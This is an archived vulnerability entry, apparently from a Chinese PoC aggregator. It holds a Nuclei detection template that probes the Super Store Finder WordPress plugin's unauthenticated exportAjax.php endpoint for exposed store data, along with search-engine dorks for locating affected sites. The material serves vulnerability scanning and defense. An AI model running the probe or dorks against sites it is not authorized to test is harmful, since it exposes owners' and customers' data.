---
title: 'wp-superstorefinder-misconfig: Superstorefinder WP-plugin - Security Misconfigurations'
cve: ''
severity: 中危
type: ''
vendor: superstorefinder
product: superstorefinder
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-superstorefinder-misconfig.yaml
biupoc_url: https://poc.biu.life/ti/Sy0Zv6HNVJb6lH-s9Zfh8WHyZVjhDfwqhDmVb4ghvYsLv0jZB71cJMzKSwfWz32B-DHanKzxWI3rmRv12SlKu-pMlAD3-UIUMU3J10Qc6B41ndmzbaaewvWvnw
references:
- https://www.scribd.com/document/750003702/nykaa
- https://wpscan.com/plugin/superstorefinder-wp/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/superstorefinder-wp/super-store-finder-697-unauthenticated-stored-cross-site-scripting
- https://patchstack.com/database/Wordpress/Plugin/superstorefinder-wp/vulnerability/wordpress-super-store-finder-plugin-7-5-cross-site-request-forgery-csrf-vulnerability
- https://github.com/advisories/GHSA-2785-34jg-2688
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-super-store-finder-for-wordpress-google-maps-store-locator-arbitrary-file-upload-6-1/
- https://wpscan.com/vulnerability/1f113757-181e-4261-872f-3c0f2e5b0ef4/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/superstorefinder-wp/super-store-finder-697-unauthenticated-local-file-inclusion
- https://github.com/advisories/GHSA-662h-m43q-2c6c
- https://superstorefinder.net/support/forums/topic/security-patch-updates-post-penetration-test/
---

# wp-superstorefinder-misconfig: Superstorefinder WP-plugin - Security Misconfigurations

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Sy0Zv6HNVJb6lH-s9Zfh8WHyZVjhDfwqhDmVb4ghvYsLv0jZB71cJMzKSwfWz32B-DHanKzxWI3rmRv12SlKu-pMlAD3-UIUMU3J10Qc6B41ndmzbaaewvWvnw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：superstorefinder
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Security misconfiguration is a common security issue that occurs when a system, application, or network is not properly configured to protect against threats and vulnerabilities.

## PoC

```yaml
id: wp-superstorefinder-misconfig

info:
  name: Superstorefinder WP-plugin - Security Misconfigurations
  author: r3Y3r53
  severity: medium
  description: |
    Security misconfiguration is a common security issue that occurs when a system, application, or network is not properly configured to protect against threats and vulnerabilities.
  reference:
    - https://cxsecurity.com/issue/WLB-2021010145
    - https://www.exploitalert.com/view-details.html?id=36983
  classification:
    cpe: cpe:2.3:a:superstorefinder:super_store_finder:*:*:*:*:wordpress:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: superstorefinder
    product: super_store_finder
    publicwww-query: /wp-content/plugins/superstorefinder-wp/
    google-query: inurl:"wp-content/plugins/superstorefinder-wp/ssf-wp-admin/pages/exportAjax.php"
  tags: wordpress,wp-plugin,superstorefinder-wp,wp,misconfig,vuln

http:
  - raw:
      - |
        GET /wp-content/plugins/superstorefinder-wp/ssf-wp-admin/pages/exportAjax.php HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "Name") && contains(body, "CategoriesTags") && contains(body, "email")'
          - 'contains(content_type, "text/html")'
        condition: and
# digest: 490a004630440220714c81155a42e5f8f583a5cc176a7f4d296386478abdad940042bcceb6d06b2e02204d6930d8f5bbce23ccdb8f381f64118c3ddd5d261e7eff51a76e43ae3701e743:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-superstorefinder-misconfig-superstorefinder-wp-plugin-security-misconfigurations.yaml`](../../pocs/2025/2025_wp-superstorefinder-misconfig-superstorefinder-wp-plugin-security-misconfigurations.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-superstorefinder-misconfig.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://wpscan.com/plugin/superstorefinder-wp/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/superstorefinder-wp/super-store-finder-697-unauthenticated-stored-cross-site-scripting
- https://patchstack.com/database/Wordpress/Plugin/superstorefinder-wp/vulnerability/wordpress-super-store-finder-plugin-7-5-cross-site-request-forgery-csrf-vulnerability
- https://github.com/advisories/GHSA-2785-34jg-2688
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-super-store-finder-for-wordpress-google-maps-store-locator-arbitrary-file-upload-6-1/
- https://wpscan.com/vulnerability/1f113757-181e-4261-872f-3c0f2e5b0ef4/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/superstorefinder-wp/super-store-finder-697-unauthenticated-local-file-inclusion
- https://github.com/advisories/GHSA-662h-m43q-2c6c
- https://superstorefinder.net/support/forums/topic/security-patch-updates-post-penetration-test/
